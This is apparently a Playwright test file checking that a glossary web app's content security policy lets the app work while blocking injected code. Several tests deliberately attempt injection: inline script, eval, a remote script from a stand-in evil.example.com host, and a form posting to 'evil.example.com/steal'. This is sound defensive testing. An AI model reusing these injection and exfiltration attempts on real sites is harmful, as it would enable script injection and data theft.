import { rmSync, writeFileSync } from 'node:fs'
import { resolve } from 'node:path'
import { type Page, expect, test } from '@playwright/test'

const PROBE = resolve(import.meta.dirname, '../../dist/probe.js')

// Runs against the built app, which carries the content security policy (see security.ts).

async function watchViolations(page: Page) {
  await page.addInitScript(() => {
    const w = window as unknown as { __csp: string[] }
    w.__csp = []
    document.addEventListener('securitypolicyviolation', e => w.__csp.push(`${e.violatedDirective}: ${e.blockedURI}`))
  })
}
const violations = (page: Page) => page.evaluate(() => (window as unknown as { __csp: string[] }).__csp)

test('the built page carries the policy and a no-referrer rule', async ({ page }) => {
  await page.goto('')
  const csp = await page.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute('content')
  expect(csp).toContain("script-src 'self'")
  expect(csp).toContain("object-src 'none'")
  expect(csp).not.toContain('unsafe-inline')
  expect(csp).not.toContain('unsafe-eval')
  await expect(page.locator('meta[name=referrer]')).toHaveAttribute('content', 'no-referrer')
  // the policy comes before any script
  const order = await page.evaluate(() => [...document.head.children].map(c => c.tagName + (c.getAttribute('http-equiv') ?? '')))
  expect(order.indexOf('METAContent-Security-Policy')).toBeLessThan(order.indexOf('SCRIPT'))
})

test('the whole app works under the policy: nothing it needs is blocked', async ({ page }) => {
  const errors: string[] = []
  page.on('console', m => {
    if (m.type() === 'error') errors.push(m.text())
  })
  page.on('pageerror', e => errors.push(e.message))
  await watchViolations(page)
  await page.route('https://glossaries.example.com/**', r =>
    r.fulfill({ status: 200, headers: { 'access-control-allow-origin': '*', 'content-type': 'text/csv' }, body: 'term,definition\nZED,A term\n' }),
  )

  await page.goto('')
  await expect(page.getByRole('combobox')).toBeVisible()
  await page.getByRole('searchbox').fill('llm')
  await expect(page.locator('.tb-result').first()).toBeVisible()
  for (const hash of ['#/browse', '#/glossaries', '#/settings', '#/help', '#/about']) {
    await page.goto(hash)
    await expect(page.getByRole('heading', { level: 1 })).toBeVisible()
  }

  // adding from a file and from an address, editing, the PIN (encryption), backup, language pack, dark mode
  await page.goto('#/glossaries')
  await page.locator('input[type=file]').setInputFiles({ name: 'a.csv', mimeType: 'text/csv', buffer: Buffer.from('term,definition\nQUX,Another\n') })
  await expect(page.locator('.tb-toast-region')).toContainText('Added')
  await page.goto('#/import?url=' + encodeURIComponent('https://glossaries.example.com/b.csv'))
  await page.getByRole('button', { name: 'Download and add' }).click()
  await expect(page).toHaveURL(/#\/$/)
  await page.goto('#/glossaries')
  await page.getByRole('button', { name: 'Actions for Cybersecurity' }).click()
  await page.getByRole('menuitem', { name: 'Add PIN protection' }).click()
  await page.getByLabel('Choose a PIN (min 4 chars)').fill('1234')
  await page.getByLabel('Confirm PIN').fill('1234')
  await page.getByRole('button', { name: 'Next' }).click()
  await page.getByRole('checkbox').check()
  await page.getByRole('button', { name: 'Set up PIN protection' }).click()
  await expect(page.locator('.tb-toast-region')).toContainText('protected')
  await page.goto('#/settings')
  await expect(page.getByRole('button', { name: 'Back up library' })).toBeEnabled()
  await Promise.all([page.waitForEvent('download'), page.getByRole('button', { name: 'Back up library' }).click()])
  await page.getByRole('radio', { name: 'Dark' }).check()
  await page.getByRole('radio', { name: 'Largest' }).check()
  await page.getByRole('button', { name: 'Install from file…' }).click()
  await page.locator('input[type=file]:not([data-testid])').setInputFiles({ name: 'p.json', mimeType: 'application/json', buffer: Buffer.from('{"_name":"ABC","settings.title":"X"}') })
  await page.getByRole('dialog').getByLabel('Language code').fill('abc')
  await page.getByRole('dialog').getByRole('button', { name: 'Install' }).click()
  await expect(page.getByRole('heading', { name: 'X', level: 1 })).toBeVisible()

  expect(await violations(page)).toEqual([])
  expect(errors.filter(e => /content security policy|refused to/i.test(e))).toEqual([])
})

test('the policy stops injected code: inline script, eval, outside scripts, and plain http', async ({ page }) => {
  await watchViolations(page)
  // The attempts run from a script file of the app's own origin (written to dist for this test) (allowed to run), the way a flaw in
  // the page would run them. page.evaluate is not used for them: it is not held to the page's policy.
  writeFileSync(PROBE, `
        const out = {}
        const inline = document.createElement('script')
        inline.textContent = 'window.__inline = 1'
        document.head.append(inline)
        out.inline = window.__inline
        try { eval('window.__eval = 1'); out.evalBlocked = false } catch { out.evalBlocked = true }
        try { new Function('window.__fn = 1')(); out.functionBlocked = false } catch { out.functionBlocked = true }
        try { setTimeout('window.__timer = 1', 0) } catch {}
        const outside = document.createElement('script')
        outside.src = 'https://evil.example.com/x.js'
        document.head.append(outside)
        const attr = document.createElement('div')
        attr.setAttribute('onclick', 'window.__attr = 1')
        document.body.append(attr)
        attr.click()
        fetch('http://insecure.example.com/a.csv').then(() => { out.httpBlocked = false }, () => { out.httpBlocked = true }).then(() => {
          setTimeout(() => {
            out.attr = window.__attr; out.e = window.__eval; out.f = window.__fn; out.t = window.__timer
            document.body.dataset.probe = JSON.stringify(out)
          }, 300)
        })
      `)
  try {
  await page.goto('')
    await expect(page.getByRole('combobox')).toBeVisible()
    await page.evaluate(() => {
      const s = document.createElement('script')
      s.src = '/termbox/web/probe.js'
      document.head.append(s)
    })
    await expect(page.locator('body')).toHaveAttribute('data-probe', /./)
    const probe = JSON.parse((await page.locator('body').getAttribute('data-probe')) ?? '{}')
    expect(probe).toEqual({ evalBlocked: true, functionBlocked: true, httpBlocked: true })
    const seen = await violations(page)
    expect(seen.some(v => v.startsWith('script-src'))).toBe(true)
    expect(seen.some(v => v.includes('evil.example.com'))).toBe(true)
    expect(seen.some(v => v.startsWith('connect-src'))).toBe(true)
  } finally {
    rmSync(PROBE, { force: true })
  }
})

test('a page cannot be turned into a form that posts somewhere else', async ({ page }) => {
  const sent: string[] = []
  page.on('request', r => {
    if (r.url().includes('evil.example.com')) sent.push(r.url())
  })
  await watchViolations(page)
  await page.goto('')
  await expect(page.getByRole('combobox')).toBeVisible()
  await page.evaluate(() => {
    const f = document.createElement('form')
    f.action = 'https://evil.example.com/steal'
    f.method = 'post'
    f.id = 'evilform'
    document.body.append(f)
    f.requestSubmit()
  })
  await page.waitForTimeout(300)
  expect((await violations(page)).some(v => v.startsWith('form-action'))).toBe(true)
  expect(sent).toEqual([]) // nothing was sent to the other site
})

test('offline still works under the policy (the service worker and its saved files are allowed)', async ({ page, context }) => {
  await watchViolations(page)
  await page.goto('')
  await expect(page.getByRole('combobox')).toBeVisible()
  await page.evaluate(async () => {
    await navigator.serviceWorker.ready
    if (!navigator.serviceWorker.controller) await new Promise<void>(r => navigator.serviceWorker.addEventListener('controllerchange', () => r(), { once: true }))
  })
  await context.setOffline(true)
  await page.reload()
  await expect(page.getByRole('combobox')).toBeVisible()
  expect(await violations(page)).toEqual([])
})

test('the built app has no design gallery page or menu item', async ({ page }) => {
  await page.goto('#/design')
  await expect(page).toHaveURL(/#\/$/)
  await page.getByRole('button', { name: 'More' }).click()
  await expect(page.getByRole('menuitem', { name: 'Design gallery' })).toHaveCount(0)
})

test('only the chosen language is downloaded, and only when it is chosen', async ({ page }) => {
  const files: string[] = []
  page.on('request', r => {
    const m = r.url().match(/assets\/([a-z]{2})-[\w-]+\.js$/)
    if (m) files.push(m[1] as string)
  })
  await page.goto('#/settings')
  await expect(page.getByRole('heading', { level: 1, name: 'Settings' })).toBeVisible()
  expect(files).toEqual([])
  await page.locator('select').first().selectOption('de')
  await expect(page.getByRole('heading', { level: 1, name: 'Einstellungen' })).toBeVisible()
  expect(files).toEqual(['de'])
})
